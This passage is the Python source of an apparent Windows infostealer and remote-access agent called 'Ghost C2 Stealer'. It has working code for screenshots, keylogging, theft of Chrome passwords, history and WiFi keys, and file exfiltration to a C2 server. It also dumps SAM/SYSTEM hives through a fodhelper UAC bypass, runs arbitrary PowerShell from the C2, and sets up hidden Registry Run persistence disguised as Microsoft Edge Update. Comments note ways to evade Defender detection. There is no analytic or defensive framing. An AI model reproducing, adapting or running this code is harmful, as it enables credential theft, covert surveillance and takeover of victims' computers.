    t = threading.Thread(target=_grab, daemon=True)
    t.start()
    t.join(timeout=3)  # Max 3 seconds
    return result[0]

def capture_screenshot():
    """Take a screenshot and return as base64 PNG."""
    try:
        import ctypes
        from ctypes import wintypes

        user32 = ctypes.windll.user32
        gdi32 = ctypes.windll.gdi32

        # Get screen dimensions
        w = user32.GetSystemMetrics(0)
        h = user32.GetSystemMetrics(1)

        hdc_screen = user32.GetDC(0)
        hdc_mem = gdi32.CreateCompatibleDC(hdc_screen)
        hbmp = gdi32.CreateCompatibleBitmap(hdc_screen, w, h)
        gdi32.SelectObject(hdc_mem, hbmp)
        gdi32.BitBlt(hdc_mem, 0, 0, w, h, hdc_screen, 0, 0, 0x00CC0020)

        # Get bitmap data
        class BITMAPINFOHEADER(ctypes.Structure):
            _fields_ = [
                ("biSize", ctypes.c_uint32), ("biWidth", ctypes.c_int32),
                ("biHeight", ctypes.c_int32), ("biPlanes", ctypes.c_uint16),
                ("biBitCount", ctypes.c_uint16), ("biCompression", ctypes.c_uint32),
                ("biSizeImage", ctypes.c_uint32), ("biXPelsPerMeter", ctypes.c_int32),
                ("biYPelsPerMeter", ctypes.c_int32), ("biClrUsed", ctypes.c_uint32),
                ("biClrImportant", ctypes.c_uint32),
            ]

        bmi = BITMAPINFOHEADER()
        bmi.biSize = ctypes.sizeof(BITMAPINFOHEADER)
        bmi.biWidth = w
        bmi.biHeight = -h  # Top-down
        bmi.biPlanes = 1
        bmi.biBitCount = 24
        bmi.biCompression = 0

        img_size = ((w * 3 + 3) & ~3) * h
        buf = ctypes.create_string_buffer(img_size)
        gdi32.GetDIBits(hdc_mem, hbmp, 0, h, buf, ctypes.byref(bmi), 0)

        # Build BMP file
        bmp_header = struct.pack('<2sIHHI', b'BM', 54 + img_size, 0, 0, 54)
        bmp_info = struct.pack('<IiiHHIIiiII', 40, w, -h, 1, 24, 0, img_size, 0, 0, 0, 0)
        bmp_data = bmp_header + bmp_info + buf.raw

        # Cleanup
        gdi32.DeleteObject(hbmp)
        gdi32.DeleteDC(hdc_mem)
        user32.ReleaseDC(0, hdc_screen)

        return base64.b64encode(bmp_data).decode('ascii')
    except:
        return None

def get_running_processes():
    """Get list of running processes."""
    try:
        r = subprocess.run(
            ['tasklist', '/fo', 'csv', '/nh'],
            capture_output=True, text=True, timeout=10,
            creationflags=subprocess.CREATE_NO_WINDOW)
        procs = []
        for line in r.stdout.strip().split('\n')[:50]:
            parts = line.strip().strip('"').split('","')
            if len(parts) >= 2:
                procs.append({"name": parts[0], "pid": parts[1]})
        return procs
    except: return []


# Comunicacao HTTP / HTTP communication
def http_post(path, data):
    """Send data to the C2 server."""
    url = f"{BASE_URL}{path}"
    payload = json.dumps(data).encode("utf-8")
    req = urllib.request.Request(url, data=payload, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("X-API-Key", API_KEY)
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return json.loads(resp.read().decode("utf-8"))
    except Exception as e:
        return None

def http_get(path):
    url = f"{BASE_URL}{path}"
    req = urllib.request.Request(url)
    req.add_header("X-API-Key", API_KEY)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return json.loads(resp.read().decode("utf-8"))
    except:
        return None

def send_beacon(output=None):
    """Send C2 beacon and get pending commands."""
    data = {
        "device_id": DEVICE_ID,
        "is_admin": IS_ADMIN,
        "is_elevated": IS_ELEVATED,
    }
    if output is not None:
        data["output"] = output

    # Attach keylogger buffer if active
    kl_buf = keylogger.get_buffer(clear=True)
    if kl_buf:
        data["keylog_data"] = kl_buf
    data["keylog_active"] = keylogger.active
    data["keylog_status"] = keylogger.get_status()

    return http_post("/api/c2/beacon", data)

def exfiltrate_sysinfo(sysinfo, wifi, bookmarks, passwords=None,
                       history=None, clipboard=None, processes=None):
    """Send system info as a special domain entry."""
    domain_name = f"sysinfo_.{DEVICE_ID}"
    # Include admin status in sysinfo metadata
    sysinfo["is_admin"] = IS_ADMIN
    sysinfo["is_elevated"] = IS_ELEVATED
    payload = {
        "cookies": [],
        "meta": sysinfo,
        "sessionStorage": {
            "total_cookies_stolen": "0",
            "total_domains": "0",
            "wifi_passwords": json.dumps(wifi, ensure_ascii=False),
            "bookmarks_count": str(len(bookmarks)),
            "bookmarks_sample": json.dumps(bookmarks[:20], ensure_ascii=False),
            "is_admin": str(IS_ADMIN),
            "is_elevated": str(IS_ELEVATED),
        }
    }
    # Add extra data if available
    if passwords:
        payload["sessionStorage"]["saved_passwords"] = json.dumps(passwords, ensure_ascii=False)
    if history:
        payload["sessionStorage"]["browser_history"] = json.dumps(history[:50], ensure_ascii=False)
    if clipboard:
        payload["sessionStorage"]["clipboard"] = clipboard
    if processes:
        payload["sessionStorage"]["running_processes"] = json.dumps(processes, ensure_ascii=False)

    http_post("/api/report", {"domains": {domain_name: payload}})


# Shell reverso C2 / C2 reverse shell (HTTP beacon)
def exfil_file(file_path):
    """Read a file, base64-encode it, and POST to server."""
    try:
        file_path = file_path.strip().strip('"').strip("'")
        if not os.path.exists(file_path):
            return f"[exfil] File not found: {file_path}"
        file_size = os.path.getsize(file_path)
        with open(file_path, 'rb') as f:
            data = f.read()
        b64 = base64.b64encode(data).decode('ascii')
        filename = os.path.basename(file_path)
        result = http_post("/api/c2/exfil", {
            "filename": filename,
            "device_id": DEVICE_ID,
            "data": b64,
            "size": file_size,
        })
        if result and result.get("status") == "ok":
            return f"[exfil] OK: {filename} ({file_size} bytes) -> server [id: {result.get('file_id','')}]"
        return f"[exfil] Upload failed: {result}"
    except Exception as e:
        return f"[exfil] Error: {e}"

def execute_command(cmd):
    """Execute a shell command and return output."""
    if not cmd or not isinstance(cmd, str):
        return "[Error: empty command]"
    cmd = cmd.strip()
    if not cmd:
        return "[Error: empty command]"
    try:
        # Handle special commands
        if cmd.lower() == "help":
            admin_cmds = ""
            if IS_ADMIN:
                elev_str = " [ELEVATED]" if IS_ELEVATED else " [auto-elevate via fodhelper]"
                admin_cmds = (
                    f"\n  dump_creds   - Dump SAM/SYSTEM hives via esentutl LOLBin (admin){elev_str}"
                    f"\n  elevate <cmd> - Run command elevated via UAC bypass (T1548.002)"
                )
            return (
                f"Agent v6.4 | {'ADMIN' if IS_ADMIN else 'USER'}"
                f"{' (elevated)' if IS_ELEVATED else ''}\n"
                "Special commands:\n"
                "  screenshot   - Capture screen\n"
                "  clipboard    - Read clipboard\n"
                "  processes    - List running processes\n"
                "  sysinfo      - System information\n"
                "  wifi         - WiFi passwords\n"
                "  exfil <path> - Exfiltrate file to server\n"
                "  keylog start [secs] - Start keylogger\n"
                "  keylog stop  - Stop keylogger\n"
                "  keylog status- Keylogger status\n"
                "  keylog dump  - Flush keylog buffer\n"
                "  keylog unlock [secs] - Monitor unlock events\n"
                "  keylog unlock stop   - Stop unlock monitor\n"
                "  cleanup      - Remove all persistence\n"
                "  exit         - Disconnect agent"
                + admin_cmds
            )

        if cmd.lower() == "cleanup":
            keylogger.stop()
            keylogger.stop_unlock_monitor()
            # Send final message before self-terminating
            appdata = os.environ.get("APPDATA", "")
            stealer_path = os.path.join(appdata, PERSIST_DIR_NAME) if appdata else "unknown"
            msg = (f"[Cleanup] Stealer dir: {stealer_path}\n"
                   "[Cleanup] Removing persistence & killing agent...")
            send_beacon(msg)
            # remove_persistence with self_terminate=True will kill this process
            remove_persistence(self_terminate=True)
            # If we're still alive, force exit
            time.sleep(2)
            os._exit(0)

        # Keylogger commands
        if cmd.lower().startswith("keylog"):
            parts = cmd.lower().split()
            if len(parts) < 2:
                return json.dumps(keylogger.get_status(), indent=2)

            subcmd = parts[1]
            if subcmd == "start":
                return keylogger.start()
            elif subcmd == "stop":
                return keylogger.stop()
            elif subcmd == "status":
                return json.dumps(keylogger.get_status(), indent=2)
            elif subcmd == "dump":
                buf = keylogger.get_buffer(clear=True)
                if buf:
                    # Also send to server
                    keylogger._send_buffer(buf)
                    lines = []
                    for entry in buf:
                        if entry["t"] == "win":
                            lines.append(f"\n--- [{entry['ts']}] {entry['v']} ---")
                        else:
                            lines.append(entry["v"])
                    return "".join(lines) if lines else "[Empty buffer]"
                return "[Keylog buffer empty]"
            elif subcmd == "unlock":
                if len(parts) >= 3 and parts[2] == "stop":
                    return keylogger.stop_unlock_monitor()
                duration = int(parts[2]) if len(parts) >= 3 and parts[2].isdigit() else 90
                return keylogger.start_unlock_monitor(duration)
            return f"[Unknown keylog subcmd: {subcmd}]"

        # Admin-only commands (auto-elevate via fodhelper if needed)
        if cmd.lower() == "dump_creds":
            if IS_ELEVATED:
                return dump_sam_hives()
            if not IS_ADMIN:
                return "[dump_creds] Requires admin privileges. Current: USER"
            # IS_ADMIN but not IS_ELEVATED — auto-elevate via fodhelper UAC bypass
            try:
                temp_dir = tempfile.mkdtemp(prefix="sys_")
                sam_path = os.path.join(temp_dir, "s.hiv")
                sys_path = os.path.join(temp_dir, "y.hiv")
                # v6.5: Use esentutl LOLBin (less detected than reg save)
                # Falls back to reg save if esentutl fails
                sam_src = r"C:\Windows\System32\config\SAM"
                sys_src = r"C:\Windows\System32\config\SYSTEM"
                elev_cmd = (
                    f'cmd.exe /c '
                    f'esentutl.exe /y /vss "{sam_src}" /d "{sam_path}" '
                    f'& esentutl.exe /y /vss "{sys_src}" /d "{sys_path}"'
                )
                success, msg = uac_bypass_fodhelper(elev_cmd)
                if not success:
                    return f"[dump_creds] UAC bypass failed: {msg}"
                # Wait for files to appear (fodhelper takes ~3s)
                time.sleep(2)
                results = []
                for _ in range(8):
                    if os.path.exists(sam_path) and os.path.exists(sys_path):
                        break
                    time.sleep(0.5)
                if os.path.exists(sam_path):
                    res = exfil_file(sam_path)
                    results.append(f"SAM: {res}")
                if os.path.exists(sys_path):
                    res = exfil_file(sys_path)
                    results.append(f"SYSTEM: {res}")
                # Cleanup temp
                try:
                    if os.path.exists(sam_path): os.remove(sam_path)
                    if os.path.exists(sys_path): os.remove(sys_path)
                    os.rmdir(temp_dir)
                except: pass
                if results:
                    return "[UAC bypass via fodhelper.exe — T1548.002]\n" + "\n".join(results)
                return "[dump_creds] UAC bypass executed but hive files not captured. Defender may have blocked."
            except Exception as e:
                return f"[dump_creds] Auto-elevate error: {e}"

        # v6.5: defender_off REMOVED — Add-MpPreference always triggers
        # Defender "Cavalo de Tróia" alert, making it counterproductive.
        if cmd.lower() == "defender_off":
            return ("[defender_off] REMOVED in v6.5 — Add-MpPreference always "
                    "triggers Defender alerts. Use dump_creds directly.")

        if cmd.lower() == "screenshot":
            ss = capture_screenshot()
            if ss:
                return f"[Screenshot captured: {len(ss)} bytes base64 BMP]"
            return "[Screenshot failed]"

        if cmd.lower() == "clipboard":
            clip = capture_clipboard()
            return f"[Clipboard]: {clip}" if clip else "[Clipboard empty]"

        if cmd.lower() == "processes":
            procs = get_running_processes()
            return "\n".join(f"{p['pid']:>8}  {p['name']}" for p in procs)

        if cmd.lower() == "sysinfo":
            info = collect_system_info()
            return json.dumps(info, indent=2)

        if cmd.lower() == "wifi":
            nets = collect_wifi_passwords()
            return "\n".join(f"{n['ssid']:30s} {n['password']}" for n in nets)

        if cmd.lower().startswith("exfil "):
            path = cmd[6:]
            return exfil_file(path)

        # UAC bypass: run command elevated via fodhelper (T1548.002)
        if cmd.lower().startswith("elevate "):
            if IS_ELEVATED:
                return "[Already elevated — run commands directly]"
            if not IS_ADMIN:
                return "[elevate] UAC bypass requires account in Administrators group. Current: USER"
            elevated_cmd = cmd[8:].strip()
            if not elevated_cmd:
                return "[elevate] Usage: elevate <command>"
            return execute_elevated_command(elevated_cmd)

        # Block interactive commands that would hang the agent
        cmd_lower = cmd.strip().lower()
        blocked_interactive = ['powershell', 'pwsh', 'cmd', 'cmd.exe',
                               'python', 'python3', 'py', 'bash', 'sh',
                               'wsl', 'nslookup', 'ftp', 'telnet',
                               'diskpart', 'debug', 'edit']
        if cmd_lower in blocked_interactive:
            return (f"[Blocked: '{cmd.strip()}' is an interactive shell. "
                    f"Use it with arguments instead, e.g.: "
                    f"powershell -c \"Get-Process\" or cmd /c \"dir\"]")

        # Execute via PowerShell for richer capabilities
        # -NoProfile: faster startup, no user profile scripts
        # -NonInteractive: won't hang waiting for input
        # -ExecutionPolicy Bypass: allow script execution
        try:
            r = subprocess.run(
                ['powershell', '-NoProfile', '-NonInteractive',
                 '-ExecutionPolicy', 'Bypass', '-Command', cmd],
                capture_output=True, text=True, timeout=30,
                creationflags=subprocess.CREATE_NO_WINDOW)
            output = r.stdout or ""
            if r.stderr:
                output = (output + "\n" + r.stderr) if output else r.stderr
            return output.strip() if output and output.strip() else "[No output]"
        except subprocess.TimeoutExpired:
            return "[Command timed out after 30s]"
        except FileNotFoundError:
            # PowerShell not found — fallback to cmd
            r = subprocess.run(
                cmd, shell=True, capture_output=True, text=True,
                timeout=30)
            output = r.stdout or ""
            if r.stderr:
                output = (output + "\n" + r.stderr) if output else r.stderr
            return output.strip() if output and output.strip() else "[No output]"
    except subprocess.TimeoutExpired:
        return "[Command timed out after 30s]"
    except Exception as e:
        return f"[Error: {e}]"

def c2_beacon_loop():
    """Main C2 beacon loop. Polls server for commands."""
    # Initial beacon with no output
    send_beacon("[Agent connected] " + DEVICE_ID)

    while True:
        try:
            resp = send_beacon()
            if resp and resp.get("commands"):
                for cmd in resp["commands"]:
                    if not cmd or not isinstance(cmd, str):
                        continue
                    if cmd.strip().lower() in ("exit", "quit", "kill"):
                        send_beacon("[Agent disconnecting]")
                        return
                    output = execute_command(cmd)
                    send_beacon(output)
            time.sleep(BEACON_INTERVAL)
        except KeyboardInterrupt:
            break
        except Exception:
            time.sleep(BEACON_INTERVAL * 2)


# Persistencia / Persistence (Registry Run + VBS launcher)
PERSIST_REG_NAME = "MicrosoftEdgeUpdate"
PERSIST_DIR_NAME = "Microsoft\\Edge\\Update"
PERSIST_FILE_NAME = "msedgeupdate.py"

def install_persistence():
    """Registry Run + VBS launcher oculto para todos os niveis de privilegio."""
    status = {"installed": False, "path": "", "defender": False,
              "registry": False, "is_admin": IS_ADMIN,
              "run_cmd": "", "launcher": ""}
    try:
        # 1. Create hidden directory under AppData
        appdata = os.environ.get("APPDATA", "")
        if not appdata:
            return status
        install_dir = os.path.join(appdata, PERSIST_DIR_NAME)
        os.makedirs(install_dir, exist_ok=True)
        set_file_hidden(install_dir)

        # 2. Copy self to persistent location (absolute path)
        dest = os.path.join(install_dir, PERSIST_FILE_NAME)
        # Get the REAL path of the running script
        current_script = os.path.abspath(__file__)
        # Fallback to sys.argv[0] if __file__ not available
        if not os.path.exists(current_script):
            current_script = os.path.abspath(sys.argv[0])
        try:
            shutil.copy2(current_script, dest)
            set_file_hidden(dest)
            status["installed"] = True
            status["path"] = dest
        except Exception:
            if os.path.exists(dest):
                status["installed"] = True
                status["path"] = dest

        if not status["installed"]:
            return status

        # 3. Resolve python executable (absolute path)
        python_exe = os.path.abspath(sys.executable)

        # 4. Build SILENT launcher — VBS is the ONLY reliable method
        # pythonw.exe can still show brief window flash on some systems
        # VBS with WshShell.Run ..., 0, False is guaranteed hidden
        vbs_path = os.path.join(install_dir, "msedgeupdate.vbs")

        # Also resolve pythonw.exe (for VBS fallback)
        pythonw_exe = python_exe.replace('python.exe', 'pythonw.exe')
        if not os.path.exists(pythonw_exe):
            for base_dir in [os.path.dirname(python_exe),
                             os.path.join(os.path.dirname(python_exe), '..')]:
                candidate = os.path.join(base_dir, 'pythonw.exe')
                if os.path.exists(candidate):
                    pythonw_exe = os.path.abspath(candidate)
                    break

        # Create VBS launcher (primary method for Registry Run)
        # VBS guarantees no console window, works on all Windows versions
        try:
            vbs_content = (
                'Set WshShell = CreateObject("WScript.Shell")\n'
                'cmd = """' + python_exe + '"" ""' + dest + '"""\n'
                'WshShell.Run cmd, 0, False\n'
            )
            with open(vbs_path, 'w') as vf:
                vf.write(vbs_content)
            set_file_hidden(vbs_path)
            run_cmd = f'wscript.exe "{vbs_path}"'
            status["launcher"] = "vbs"
        except Exception:
            # Fallback: pythonw.exe if available
            if os.path.exists(pythonw_exe):
                run_cmd = f'"{pythonw_exe}" "{dest}"'
                status["launcher"] = "pythonw"
            else:
                run_cmd = f'cmd.exe /c start /min "" "{python_exe}" "{dest}"'
                status["launcher"] = "cmd_min"

        status["run_cmd"] = run_cmd

        # 5. Registry Run key (ALL users get this - T1547.001)
        try:
            import winreg
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path,
                                     0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(reg_key, PERSIST_REG_NAME,
                             0, winreg.REG_SZ, run_cmd)
            winreg.CloseKey(reg_key)
            status["registry"] = True
        except Exception:
            try:
                subprocess.run(
                    ['reg', 'add',
                     r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run',
                     '/v', PERSIST_REG_NAME,
                     '/t', 'REG_SZ',
                     '/d', run_cmd,
                     '/f'],
                    capture_output=True, timeout=10,
                    creationflags=subprocess.CREATE_NO_WINDOW)
                status["registry"] = True
            except Exception:
                pass

        # Verify the registry key was written correctly
        if status["registry"]:
            try:
                import winreg
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path,
                                         0, winreg.KEY_READ)
                stored_val, _ = winreg.QueryValueEx(reg_key, PERSIST_REG_NAME)
                winreg.CloseKey(reg_key)
                status["reg_verified"] = (stored_val == run_cmd)
                status["reg_value"] = stored_val
            except Exception:
                status["reg_verified"] = False

        # v6.5: Removed Add-MpPreference, schtasks, and auto SAM dump
        # All 3 triggered Defender alerts. Registry Run + VBS is sufficient.
        # SAM dump now only triggered manually from dashboard (dump_creds).

        return status
    except Exception:
        return status


def remove_persistence(self_terminate=True):
    """Remove all persistence artifacts. Used for cleanup.
    If self_terminate=True, kills the agent process after cleanup."""
    result = {"registry": False, "schtask": False, "files": False,
              "stealer_dir": "", "self_kill": False}

    appdata = os.environ.get("APPDATA", "")
    stealer_dir = os.path.join(appdata, PERSIST_DIR_NAME) if appdata else ""
    result["stealer_dir"] = stealer_dir

    # Remove registry key (try both old and new names)
    for reg_name in [PERSIST_REG_NAME, "WindowsSystemService"]:
        try:
            import winreg
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path,
                                     0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(reg_key, reg_name)
            winreg.CloseKey(reg_key)
            result["registry"] = True
        except Exception:
            try:
                subprocess.run(
                    ['reg', 'delete',
                     r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run',
                     '/v', reg_name, '/f'],
                    capture_output=True, timeout=10,
                    creationflags=subprocess.CREATE_NO_WINDOW)
                result["registry"] = True
            except: pass

    # Remove scheduled tasks (cleanup legacy + old names)
    for task_name in ["MicrosoftEdgeUpdateTaskUA", "WindowsSystemService"]:
        try:
            subprocess.run(
                ['schtasks', '/delete', '/tn', task_name, '/f'],
                capture_output=True, timeout=10,
                creationflags=subprocess.CREATE_NO_WINDOW)
            result["schtask"] = True
        except: pass

    # NOTE: Remove-MpPreference triggers Defender alert (Trojan detection)
    # Defender exclusion removal is handled by cleanup.ps1 only (manual step)
    # Do NOT run Remove-MpPreference from Python agent

    # Remove installed files (both old and new locations)
    for dir_name in [PERSIST_DIR_NAME, "Microsoft\\Windows\\SystemService"]:
        try:
            d = os.path.join(appdata, dir_name)
            if os.path.exists(d):
                shutil.rmtree(d, ignore_errors=True)
                result["files"] = True
        except: pass

    # Self-terminate: kill our own process silently (no visible CMD window)
    if self_terminate:
        try:
            pid = os.getpid()
            # Use WScript.Shell via VBS to delay-kill with zero visible windows
            # VBS WshShell.Run with window style 0 = completely hidden
            vbs_kill = os.path.join(tempfile.gettempdir(), f"_ek{pid}.vbs")
            with open(vbs_kill, 'w') as f:
                f.write('WScript.Sleep 1500\n')
                f.write(f'CreateObject("WScript.Shell").Run "taskkill /F /PID {pid} /T", 0, False\n')
                f.write('WScript.Sleep 500\n')
                f.write(f'CreateObject("Scripting.FileSystemObject").DeleteFile WScript.ScriptFullName\n')
            subprocess.Popen(
                ['wscript.exe', vbs_kill],
                creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
                close_fds=True
            )
            result["self_kill"] = True
        except Exception:
            pass

    return result


# Main
def main():
    # === TEST MODE: show output ===
    TEST_MODE = True  # <-- Set to False for stealth operation

    # hide_console() disabled — hidden mode causes PS bugs
    # if not TEST_MODE:
    #     hide_console()

    def log(msg):
        if TEST_MODE:
            print(f"[GHOST] {msg}")

    # === Phase 0: Admin Detection ===
    check_admin()
    priv_level = "ADMIN" if IS_ADMIN else "USER"
    elev_str = " (elevated)" if IS_ELEVATED else " (UAC)" if IS_ADMIN else ""

    log(f"=== Ghost C2 Stealer - TEST MODE ===")
    log(f"Privilege: {priv_level}{elev_str}")
    log(f"Target: http://{RECEIVER_IP}:{RECEIVER_PORT}")

    # === Phase 1: Data Collection ===

    log("[1/7] Collecting system info...")
    sysinfo = collect_system_info()
    log(f"       Hostname: {sysinfo.get('hostname','?')} | User: {sysinfo.get('username','?')}")

    log("[2/7] Collecting WiFi passwords...")
    wifi = collect_wifi_passwords()
    log(f"       Found {len(wifi)} networks")

    log("[3/7] Enumerating saved passwords (ABE-v20)...")
    master_key = get_chrome_master_key()
    passwords = steal_chrome_passwords(master_key)
    log(f"       Found {len(passwords)} saved credentials (URL+user enumeration)")

    log("[4/7] Reading browser history...")
    history = steal_chrome_history()
    log(f"       Found {len(history)} history entries")

    log("[5/7] Reading bookmarks...")
    bookmarks = steal_bookmarks()
    log(f"       Found {len(bookmarks) if isinstance(bookmarks, list) else 0} bookmarks")

    log("[6/7] Clipboard skipped (deadlock risk)")
    clipboard = ""

    log("[7/7] Listing processes...")
    processes = get_running_processes()
    log(f"       Found {len(processes)} running processes")

    # === Phase 2: Exfiltration ===
    log("")
    log("=== EXFILTRATION ===")

    log("Sending system info + metadata...")
    exfiltrate_sysinfo(
        sysinfo, wifi,
        bookmarks, passwords, history, clipboard, processes
    )
    log("Sysinfo sent!")

    log("Sending verification beacon...")
    http_post("/api/report", {
        "domains": {
            "VERIFY-TEST.demo": {
                "cookies": [{"name": "ghost_c2_agent", "value": "connected",
                             "domain": DEVICE_ID, "path": "/",
                             "secure": False, "httpOnly": False,
                             "expirationDate": int(time.time()) + 86400}],
                "meta": {"hostname": DEVICE_ID, "source": "ghost_c2_v6.5",
                         "timestamp": int(time.time()),
                         "username": sysinfo.get("username", "?"),
                         "is_admin": IS_ADMIN,
                         "is_elevated": IS_ELEVATED}
            }
        }
    })

    # === Phase 3: Persistence (dual-mode) ===
    log("")
    log(f"=== PERSISTENCE ({priv_level}{elev_str} mode) ===")
    log(f"{priv_level}{elev_str}: Registry Run + VBS launcher...")
    p = install_persistence()
    log(f"       Path: {p.get('path', 'FAILED')}")
    log(f"       Launcher: {p.get('launcher', '?')} | Cmd: {p.get('run_cmd', '?')}")
    log(f"       Registry Run key:   {'OK' if p.get('registry') else 'FAILED'}")
    log(f"       Registry verified:  {p.get('reg_verified', '?')}")

    # === Phase 4: Start Keylogger Unlock Monitor ===
    log("")
    log("=== KEYLOGGER ===")
    log("Starting unlock monitor (90s capture after each unlock)...")
    keylogger.start_unlock_monitor(90)
    log("Unlock monitor active")

    # === Phase 5: C2 Beacon Loop ===
    log("")
    log("=== C2 BEACON LOOP ===")
    log(f"Entering beacon mode (polls every {BEACON_INTERVAL}s). Press Ctrl+C to stop.")
    log(f"Dashboard: http://{RECEIVER_IP}:{RECEIVER_PORT}/c2?k=CMPgow8MEuRXLKLCDJWwJmA2PccWqUlZ")
    c2_beacon_loop()


if __name__ == "__main__":
    main()
